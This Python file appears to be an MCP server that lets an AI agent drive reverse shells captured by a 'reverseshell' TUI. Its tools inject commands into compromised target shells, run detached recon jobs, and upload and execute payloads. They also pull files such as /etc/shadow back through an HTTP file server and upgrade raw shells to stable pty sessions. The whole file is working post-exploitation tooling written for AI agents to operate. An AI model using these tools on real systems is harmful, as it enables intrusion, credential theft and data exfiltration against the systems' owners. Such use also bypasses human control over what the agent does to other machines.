#!/usr/bin/env python3
"""MCP server for the reverseshell TUI CLI bridge.

Exposes the ./cli bridge (unix socket served by each running TUI instance) as
MCP tools: inject commands into the connected target shell, inspect/repair the
session, send SIGINT, and move files via the TUI's HTTP file server (download =
target pushes to downloads/, upload = target pulls a staged file).

Bridge protocol (same as ./cli):
  connect -> optional "@timeout <n>\\n" -> "<message>\\n" -> read until EOF
  A reply starting with "ERR " is an error. Messages: plain command lines,
  @dl/@ul transfers, @status/@ping/@sigint/@stabilize/@cancel, @cwd, and
  @run_b64/@run_async/@run_async_b64/@job (multi-line scripts and detached
  jobs — see the exec/exec_async/job_status tools).

Calls to the same TUI instance are serialised (one command/transfer at a time);
transient "busy" replies are retried, and empty replies become clear errors
instead of silent success.
"""
import base64
import glob
import logging
import os
import re
import socket
import threading
import time

import anyio.to_thread
from mcp.server.fastmcp import FastMCP

# --- SDK hardening (observed crash 2026-12-06, thoughts item 1) -----------
# When the client cancels a request while a tool is still running (e.g. an
# exec that outlived the client's patience), RequestResponder.cancel() marks
# it completed; the late tool result then hits `assert not self._completed`
# in respond(), the AssertionError escapes the per-request task, the task
# group tears down and the server process exits 1. Two contained fixes,
# applied before the server runs:
#   1. swallow late/second responses instead of asserting;
#   2. contain any exception from a request task so one bad request can
#      never kill the process (cancellation still propagates — asyncio's
#      CancelledError is a BaseException and is not caught here).
# A watchdog/supervisor restart is pointless for stdio: the client owns the
# subprocess, so a restart would orphan it.
from mcp.server.lowlevel import Server as _LowlevelServer
from mcp.shared.session import RequestResponder as _RequestResponder

_log = logging.getLogger("reverseshell")

_orig_respond = _RequestResponder.respond


async def _respond_once(self, response):
    if self._completed:
        _log.warning("dropping late response for request %s", self.request_id)
        return
    await _orig_respond(self, response)


_RequestResponder.respond = _respond_once

_orig_handle_message = _LowlevelServer._handle_message


async def _handle_message_contained(self, *args, **kwargs):
    try:
        await _orig_handle_message(self, *args, **kwargs)
    except Exception:
        _log.exception("request task failed (contained — server stays up)")


_LowlevelServer._handle_message = _handle_message_contained

DIR = os.path.dirname(os.path.abspath(__file__))
DEFAULT = os.path.join(DIR, ".cli.sock")

mcp = FastMCP(
    "reverseshell",
    instructions=(
        "Drive reverse shells captured by the reverseshell TUI (reverseshell/). "
        "Each running TUI instance (./shell or ./shell NAME) serves a unix-socket "
        "bridge; the exec tool injects a command into its connected target shell "
        "and returns the captured output. For slow recon (find /, package ops) "
        "use exec_async + job_status instead of blocking; for output larger than "
        "a few KB use exec_download (redirects to a file, then fetches it); "
        "exec_payload uploads a local file and runs a command referencing it "
        "via {file}. sessions reports ports, session ids, pty/stability and "
        "transfer progress; status gives the same detail for every instance; "
        "interrupt sends SIGINT (cancels a running command on pty shells); "
        "stabilize launches a detached pty shell now; set_cwd pins a working "
        "directory for later execs. download/upload move files through the TUI's "
        "HTTP file server: download makes the target push a file to "
        "reverseshell/downloads/, upload makes the target pull a local file "
        "(Linux: /tmp/<name>, Windows: C:\\Windows\\Temp\\<name>). Pass "
        "instance=<name> when several TUI instances are running; omit it to use "
        "the default socket (or the only named one)."
    ),
)


class BridgeError(RuntimeError):
    pass


_locks = {}
_locks_guard = threading.Lock()


def _lock_for(path):
    with _locks_guard:
        return _locks.setdefault(path, threading.Lock())


def pick_socket(instance=None):
    """Same selection rules as ./cli: named instance, else default, else the only one."""
    if instance:
        path = os.path.join(DIR, f".cli-{instance}.sock")
        if not os.path.exists(path):
            raise BridgeError(
                f"no bridge for instance {instance!r} ({os.path.basename(path)}) "
                f"— is ./shell {instance} running?")
        return path
    if os.path.exists(DEFAULT):
        return DEFAULT
    found = sorted(glob.glob(os.path.join(DIR, ".cli-*.sock")))
    if len(found) == 1:
        return found[0]
    if not found:
        raise BridgeError("no bridge sockets found — start ./shell first")
    names = ", ".join(os.path.basename(p)[5:-5] for p in found)
    raise BridgeError(f"multiple instances running ({names}) — pass instance=<name>")


def _once(path, message, timeout):
    """One connect/send/receive round trip. Returns (text, timed_out)."""
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.settimeout(timeout + 10)
    try:
        s.connect(path)
    except OSError:
        raise BridgeError(
            f"revshell TUI not running ({os.path.basename(path)}) "
            f"— start ./shell first")
    timed_out = False
    out = b""
    try:
        if timeout != 30:
            s.sendall(f"@timeout {timeout}\n".encode())
        s.sendall(message.encode() + b"\n")
        try:
            while True:
                chunk = s.recv(65536)
                if not chunk:
                    break
                out += chunk
        except socket.timeout:
            timed_out = True
    finally:
        s.close()
    return out.decode(errors="replace"), timed_out


def bridge_call(message, timeout=30, instance=None):
    """Send one bridge message, return the TUI's reply. Raises BridgeError on
    ERR replies / connection problems / silent timeouts. Blocking — run via
    anyio.to_thread."""
    path = pick_socket(instance or None)
    attempts = 0
    while True:
        with _lock_for(path):
            text, timed_out = _once(path, message, timeout)
        if text.startswith("ERR busy") and attempts < 6:
            attempts += 1
            time.sleep(0.5)
            continue
        break
    if text.startswith("ERR "):
        raise BridgeError(text.strip())
    if not text:
        if timed_out:
            raise BridgeError(
                f"no reply within {timeout}s — the command may still be "
                f"running; retry with a larger timeout, use exec_async + "
                f"job_status for long jobs, or sessions to inspect")
        # empty reply with no timeout = a silent command (no stdout/stderr,
        # or everything redirected to a file). Not an error — same semantics
        # as ./cli, which prints nothing and exits 0.
        return ""
    if not text.endswith("\n"):
        text += "\n"
    return text


async def _call(message, timeout, instance):
    return await anyio.to_thread.run_sync(
        lambda: bridge_call(message, timeout=timeout, instance=instance))


def _run_message(command):
    """Bridge message for a command.

    The bridge is line-based, so a multi-line command (heredoc, multi-line
    script) would arrive as several messages and jam the queue. Multi-line
    commands travel as one base64 line; the TUI decodes and wraps them per
    target kind (linux: `... | base64 -d | bash`, win: `iex` of the decoded
    text). Single-line commands are sent verbatim as before."""
    if "\n" in command or "\r" in command:
        return "@run_b64 " + base64.b64encode(command.encode()).decode()
    return command


@mcp.tool()
async def exec(command: str, instance: str = "", timeout: int = 30,
               cwd: str = "") -> str:
    """Run a command in the shell connected to a reverseshell TUI and return
    its output (per-command markers; a timed-out command's late output is
    discarded, never mixed into the next call). timeout = seconds to wait for
    output (default 30) — for longer recon don't block: use exec_async +
    job_status. For output larger than a few KB use exec_download. cwd =
    optional working directory: applied before this command AND kept for
    later execs on this instance (set once with set_cwd). Multi-line
    scripts (heredocs) are base64-wrapped automatically."""
    if cwd:
        await _call(f"@cwd {cwd}", 10, instance)
    return await _call(_run_message(command), timeout, instance)


@mcp.tool()
async def set_cwd(path: str, instance: str = "") -> str:
    """Set the per-instance working directory: every later exec command is
    prefixed with `cd -- <path>;` (Set-Location on Windows targets), so
    relative paths and command chains behave like one terminal session.
    Pass "" to clear."""
    # the bridge strips trailing whitespace from every line, so a bare
    # "@cwd " would arrive as "@cwd" and be read as a GET; send a quoted
    # empty string for the clear case so the TUI unquotes it to "" and resets
    msg = f"@cwd {path}" if path else '@cwd ""'
    return await _call(msg, 10, instance)


@mcp.tool()
async def exec_async(command: str, instance: str = "") -> str:
    """Start a long-running command WITHOUT waiting for it (detached job).
    Returns `ok job=<id>` immediately (plus `queued=<n>` if the run queue is
    busy); poll job_status(job_id) for the result. Use for slow recon
    (find /, package ops, systemctl) that would blow an exec timeout or kill
    the session otherwise. Queue depth is 8; finished jobs keep their full
    captured output (status done/timeout/disconnected) until 50 newer jobs
    push them out."""
    if "\n" in command or "\r" in command:
        msg = "@run_async_b64 " + base64.b64encode(command.encode()).decode()
    else:
        msg = "@run_async " + command
    return await _call(msg, 10, instance)


@mcp.tool()
async def job_status(job_id: int, instance: str = "") -> str:
    """Poll an exec_async job. While pending it reports `status=queued`
    (waiting behind a slower job in the run queue) or `status=running` with
    elapsed seconds; once finished it returns the captured output with
    status done/timeout/disconnected."""
    return await _call(f"@job {job_id}", 10, instance)


@mcp.tool()
async def exec_payload(local_path: str, command: str, instance: str = "",
                       timeout: int = 120, exec_timeout: int = 60) -> str:
    """Upload local_path to the target, then run `command` with every {file}
    replaced by the remote destination (/tmp/<name> on Linux,
    C:\\Windows\\Temp\\<name> on Windows). One round trip for the
    write-payload → upload → `curl --data @{file}` pattern. timeout = seconds
    for the upload; exec_timeout = seconds for the command's output."""
    up = await _call(f"@ul {local_path}", timeout, instance)
    m = re.search(r"-> (\S+)\s*$", up.strip().rsplit("\n", 1)[-1])
    if not m:
        return f"upload did not confirm a destination: {up.strip()}"
    cmd = command.replace("{file}", m.group(1))
    return await _call(_run_message(cmd), exec_timeout, instance)


@mcp.tool()
async def exec_download(command: str, remote_out: str, instance: str = "",
                        timeout: int = 300, dl_timeout: int = 120) -> str:
    """Run `command` on the target with its stdout+stderr redirected to
    remote_out, then fetch that file through the HTTP file server into
    downloads/. For big outputs (DB dumps, flow JSON) that would be truncated
    inline. remote_out must be a single path without spaces or quotes (quote
    it yourself if needed). timeout = seconds the command may run (a timeout
    still leaves the file, partially written); dl_timeout = fetch budget.
    The remote file is left in place."""
    await _call(_run_message(f"({command}) > {remote_out} 2>&1"),
                timeout, instance)
    return await _call(f"@dl {remote_out}", dl_timeout, instance)


@mcp.tool()
async def download(remote_path: str, instance: str = "", timeout: int = 120) -> str:
    """Make the target push a file to the TUI's HTTP file server; it is saved
    in reverseshell/downloads/ (collision-safe suffixes). remote_path is a path
    ON THE TARGET, e.g. /etc/shadow or C:\\Users\\bob\\flag.txt. Falls back to
    base64 through the shell if the target cannot reach the HTTP port.
    timeout = seconds to wait (default 120)."""
    return await _call(f"@dl {remote_path}", timeout, instance)


@mcp.tool()
async def upload(local_path: str, instance: str = "", timeout: int = 120) -> str:
    """Make the target pull local_path from the TUI's HTTP file server. The
    file lands in /tmp/<name> on Linux targets, C:\\Windows\\Temp\\<name> on
    Windows targets. local_path is a path ON THIS MACHINE. Falls back to base64
    through the shell if the target cannot reach the HTTP port. timeout =
    seconds to wait (default 120)."""
    return await _call(f"@ul {local_path}", timeout, instance)


@mcp.tool()
async def sessions(instance: str = "") -> str:
    """Report the TUI's ports, active session, all sessions (raw/stable,
    pty yes/no, bootstrapped) and any running transfer. Use this to check
    whether Ctrl+C can cancel (pty=1) and whether a stable shell is up."""
    return await _call("@status", 10, instance)


@mcp.tool()
async def interrupt(instance: str = "") -> str:
    """Send SIGINT (Ctrl+C) to the connected shell. Cancels the running command
    only when the session has a pty (see sessions: pty=1); on a raw shell the
    byte is harmless but cannot signal the remote process group."""
    return await _call("@sigint", 10, instance)


@mcp.tool()
async def stabilize(instance: str = "") -> str:
    """Launch a detached pty shell now (same as the TUI's Ctrl+T): the current
    shell is asked to start setsid python3 pty.spawn (script/setsid bash
    fallbacks), and the TUI switches to the new stable session when it
    connects. Normally this happens automatically 0.35s after a raw connect."""
    return await _call("@stabilize", 10, instance)


@mcp.tool()
async def cancel(instance: str = "") -> str:
    """Abort the in-flight file transfer (sends SIGINT first)."""
    return await _call("@cancel", 10, instance)


@mcp.tool()
async def status() -> str:
    """Per-instance detail for every running TUI — the same lines `cli
    --status` prints: ports, connection state, sessions (raw/stable, pty),
    in-progress transfer and cwd. Instances that do not answer are marked."""
    socks = sorted(glob.glob(os.path.join(DIR, ".cli-*.sock")))
    if os.path.exists(DEFAULT):
        socks.insert(0, DEFAULT)
    if not socks:
        return "no TUI instances running (no .cli*.sock files in reverseshell/)"
    blocks = []
    for path in socks:
        name = os.path.basename(path)
        tag = " (default)" if path == DEFAULT else ""
        try:
            text, _ = _once(path, "@status", 5)
        except BridgeError as exc:
            blocks.append(f"== {name}{tag} ==\n{exc}")
            continue
        lines = text.strip().splitlines()
        if not lines or lines[0].startswith("ERR "):
            blocks.append(f"== {name}{tag} ==\nnot answering")
        else:
            blocks.append(f"== {name}{tag} ==\n" + "\n".join(lines))
    return "\n".join(blocks)


if __name__ == "__main__":
    mcp.run(transport="stdio")
